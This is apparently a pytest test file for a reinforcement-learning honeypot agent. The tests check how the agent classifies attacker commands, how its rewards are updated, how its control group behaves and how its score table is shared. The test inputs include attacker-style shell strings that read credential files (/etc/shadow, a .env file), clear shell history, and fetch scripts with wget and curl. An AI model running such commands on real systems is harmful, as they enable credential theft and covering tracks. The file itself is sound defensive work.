"""The Q-learning agent: plain-words behaviour, shared table, control group."""

import random

import pytest

from agent import ACTIONS, FRICTION, INTEL_VALUE, QLearningAgent, classify


class MemoryState:
    def __init__(self):
        self.state = None

    def load_state(self):
        return self.state

    def save_state(self, state):
        self.state = state
        return True


def make(**kw):
    kw.setdefault("explore", False)
    kw.setdefault("control_share", 0.0)
    return QLearningAgent(rng=random.Random(1), **kw)


def test_classifies_new_attack_kinds():
    assert classify("ssh j.harper@db-prod-01") == "lateral_movement"
    assert classify("cat /var/www/portal/.env") == "credential_access"
    assert classify("ip a") == "discovery"
    assert classify("history -c") == "cleanup"
    assert classify("ls -la") == "none"


def test_state_includes_bot_or_human():
    agent = make()
    bot = agent.new_session()
    human = agent.new_session(interactive=True)
    assert agent.state_of("ls", bot)[1].endswith("|bot")
    assert agent.state_of("ls", human)[1].endswith("|human")
    bot.used_breadcrumb = True
    assert agent.state_of("ls", bot)[1].endswith("|human")


def test_first_answers_are_sensible_before_learning():
    agent = make()
    t = agent.new_session()
    assert agent.decide("cat /etc/shadow", t)[0] == "FAKE"
    assert agent.decide("ls", t)[0] == "ALLOW"


def test_reward_and_shrinking_step():
    agent = make()
    t = agent.new_session()
    _, first = agent.decide("ls", t)               # ALLOW in none|early|bot
    agent.decide("wget http://x/y.sh", t)           # attacker carried on with a download
    expected = 1.0 + INTEL_VALUE["download"] - FRICTION["ALLOW"]
    assert agent.q[(first.state, "ALLOW")] == pytest.approx(expected)  # first try counts fully
    t2 = agent.new_session()
    agent.decide("ls", t2)
    agent.end_session(t2)                           # attacker left: −1
    # second experience counts half: old + 1/2 × (−1 − old)
    assert agent.q[(first.state, "ALLOW")] == pytest.approx(expected + 0.5 * (-1 - expected))
    assert agent.n[(first.state, "ALLOW")] == 2


def test_exploration_shrinks_with_experience():
    agent = make()
    assert agent.exploration("x") == pytest.approx(0.30)
    agent.sn["x"] = 20
    assert agent.exploration("x") == pytest.approx(0.15)
    agent.sn["x"] = 10_000
    assert agent.exploration("x") == pytest.approx(0.05)


def test_control_group_is_static_and_never_learns():
    agent = make(control_share=1.0)
    t = agent.new_session()
    assert t.policy == "static"
    assert agent.decide("cat /etc/shadow", t)[0] == "ALLOW"
    agent.decide("wget http://x", t)
    agent.end_session(t)
    assert agent.q == {}


def test_learned_values_survive_a_restart():
    store = MemoryState()
    first = make(state_manager=store)
    first.q[("download|early|bot", "FAKE")] = 0.7
    first.n[("download|early|bot", "FAKE")] = 3
    first.save_state()
    second = make(state_manager=store)
    assert second.q == first.q and second.n == first.n


class FakePipe:
    def __init__(self, store):
        self.store, self.ops = store, []

    def hincrbyfloat(self, key, field, d):
        self.ops.append(("f", key, field, d))

    def hincrby(self, key, field, d):
        self.ops.append(("i", key, field, d))

    def hset(self, key, field, v):
        pass

    def hgetall(self, key):
        self.ops.append(("get", key))

    async def execute(self):
        out = []
        for op in self.ops:
            if op[0] in ("f", "i"):
                h = self.store.setdefault(op[1], {})
                h[op[2]] = h.get(op[2], 0) + op[3]
                out.append(h[op[2]])
            else:
                out.append({k: str(v) for k, v in self.store.get(op[1], {}).items()})
        return out


class FakeRedis:
    def __init__(self):
        self.store = {}

    def pipeline(self, transaction=False):
        return FakePipe(self.store)


async def test_two_honeypots_share_one_score_table():
    redis = FakeRedis()
    ssh, tel = make(), make()
    for agent, cmd in ((ssh, "wget http://a"), (tel, "curl http://b")):
        t = agent.new_session()
        agent.decide("ls", t)
        agent.decide(cmd, t)
        agent.end_session(t)
    assert await ssh.sync(redis) and await tel.sync(redis)
    await ssh.sync(redis)
    assert ssh.q == tel.q and ssh.n == tel.n
    key = ("none|early|bot", "ALLOW")
    assert ssh.n[key] == 2                       # both honeypots' experience counted


def test_actions():
    assert ACTIONS == ("ALLOW", "DELAY", "FAKE", "TARPIT", "BLOCK")


def test_our_own_delays_do_not_make_a_bot_look_human():
    import time as _t
    agent = make()
    t = agent.new_session()
    for cmd in ("cd /tmp", "wget http://x/a", "chmod +x a"):
        agent.decide(cmd, t)
        _t.sleep(0.01)          # honeypot "thinking" (would be DELAY/TARPIT in real life)
        agent.answered(t)       # bot answers instantly after our reply
    assert all(g < 0.01 for g in t.gaps) and t.profile == "bot"
